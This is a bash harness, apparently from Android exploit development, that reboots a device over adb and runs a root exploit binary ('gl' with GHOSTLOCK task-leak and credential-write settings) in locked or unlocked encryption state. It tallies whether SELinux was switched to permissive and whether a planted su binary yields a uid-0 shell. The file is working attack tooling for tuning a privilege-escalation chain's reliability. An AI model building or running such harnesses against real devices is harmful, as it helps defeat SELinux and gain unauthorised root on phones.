#!/usr/bin/env bash
# fbe_trial.sh  bfu|afu  <tag>
#
# One measured trial of the dace chain, stamped with the FBE/unlock state, so
# "is it less reliable after unlocking?" becomes a number instead of a feeling.
#
#   bfu : reboot, DO NOT unlock, run            (fully automatic)
#   afu : reboot, wait for the human to enter the PIN, then run
#
# Env:
#   GL_BIN=./gl101       binary to run inside /data/local/tmp
#   DACE_SKIP_REBOOT=1   assume the caller already rebooted (used by the AFU
#                        flow, where the reboot happens before the unlock ask)
#
# Verdict vocabulary (first match wins):
#   CRASH                 the device is gone after the run
#   ROOT                  glroot.sock exists AND `su -c 'id -u'` printed 0
#   permissive-only       policy off but no root shell
#   root-under-enforcing  payload fired (GLROOT) yet enforce is still 1
#   W1-failed             nothing landed
#
# Two traps this harness has already fallen into, both fixed here:
#  1) `d 'cmd'` passes the whole string as ONE argv to adb, which then treats it
#     as a subcommand ("unknown command cat /proc/uptime") -- always use `ds`.
#  2) log lines carry ANSI colour codes, so "[+] SELinux permissive" is really
#     "\e[32m[+]\e[0mSELinux permissive": any pattern containing the space
#     between them never matches.  Match plain substrings only.
set -u
HERE="$(cd "$(dirname "$0")" && pwd)"
. "$HERE/dev.sh"
MODE="${1:-bfu}"; TAG="${2:-t1}"
LOG="$HERE/trial_${TAG}.log"
TALLY="$HERE/fbe_tally.txt"
ds() { adb -s "$S" shell "$@" 2>/dev/null; }

if [ "${DACE_SKIP_REBOOT:-0}" != "1" ]; then
  dreboot
  dwait || echo ">>> dwait 超时（设备没回来）"
  sleep 5
fi

STATE="$(dstate)"
if [ "$MODE" = "afu" ]; then
  echo ">>> [AFU] 等待解锁（最多 180s）"
  for i in $(seq 1 90); do
    STATE="$(dstate)"
    case "$STATE" in *UNLOCKED*) echo ">>> 已解锁 (t=${i}x2s)"; break;; esac
    sleep 2
  done
fi
echo ">>> mode=$MODE $STATE uptime=$(ds 'cat /proc/uptime' | tr -d '\r')"

dclean >/dev/null 2>&1
ds "rm -f /data/local/tmp/glroot.info /data/local/tmp/glroot.sock /data/local/tmp/rootproof" >/dev/null 2>&1

# Run, watching the LOCAL log so success can be spotted without touching the
# device (extra adb traffic during the spray would perturb the measurement).
( timeout 180 adb -s "$S" shell "cd /data/local/tmp && GHOSTLOCK_TASK_LEAK=1 GHOSTLOCK_MAX_ATTEMPTS=1 GHOSTLOCK_CHILD_EXIT_SECS=45 GHOSTLOCK_W2_SECOND=realcred ${GL_ENV:-} ${GL_BIN:-./gl}" >"$LOG" 2>&1 ) &
RUNPID=$!
T=0
while kill -0 "$RUNPID" 2>/dev/null; do
  sleep 5; T=$((T+5))
  if grep -aq 'shell up' "$LOG" 2>/dev/null; then
    echo ">>> 成功标记出现 (t=${T}s)"
    sleep 4
    kill "$RUNPID" 2>/dev/null
    break
  fi
  [ $((T % 20)) -eq 0 ] && echo ">>> t=${T}s 运行中…"
done
wait "$RUNPID" 2>/dev/null; RC=$?
RUNS=$T

ALIVE=0
adb devices 2>/dev/null | grep -q "^${S}[[:space:]]*device$" && ALIVE=1
PERM=$(grep -ac 'SELinux permissive' "$LOG" 2>/dev/null || true)
ROUTES=$(grep -ac 'mcast route won' "$LOG" 2>/dev/null || true)
R2=$(grep -ao 'second write routed=[0-9]*' "$LOG" | tail -1)
ROOTMARK=$(grep -ac 'GLROOT' "$LOG" 2>/dev/null || true)
ENFA=""; SOCK=""; SU=""
if [ "$ALIVE" = "1" ]; then
  ENFA=$(denforce)
  SOCK=$(ds 'ls /data/local/tmp/glroot.sock 2>/dev/null' | tr -d '\r')
  SU=$(timeout 25 adb -s "$S" shell "/data/local/tmp/su -c 'echo GLCHECK:\$(id -u):\$(getenforce)' 2>/dev/null" \
       | tr -d '\r' | grep -ao 'GLCHECK:[0-9]*:[A-Za-z]*' | tail -1 | cut -d: -f2)
fi

VERDICT="W1-failed"
[ "$PERM" = "1" ] && VERDICT="permissive-only"
[ "$ROOTMARK" != "0" ] && [ "$ENFA" != "0" ] && VERDICT="root-under-enforcing"
[ -n "$SOCK" ] && [ "$SU" = "0" ] && VERDICT="ROOT"
[ "$ALIVE" = "0" ] && VERDICT="CRASH"

printf '%s mode=%-3s state=%-28s verdict=%-20s enforce=%-3s perm=%s routes=%s %s root_mark=%s sock=%s su=%s run=%ss rc=%s alive=%s\n' \
  "$(date +%H:%M:%S)" "$MODE" "$STATE" "$VERDICT" "${ENFA:--}" "$PERM" "$ROUTES" \
  "${R2:-second_write=-}" "$ROOTMARK" "${SOCK:-none}" "${SU:--}" "$RUNS" "$RC" "$ALIVE" \
  | tee -a "$TALLY"
echo ">>> VERDICT=$VERDICT (log: $LOG)"
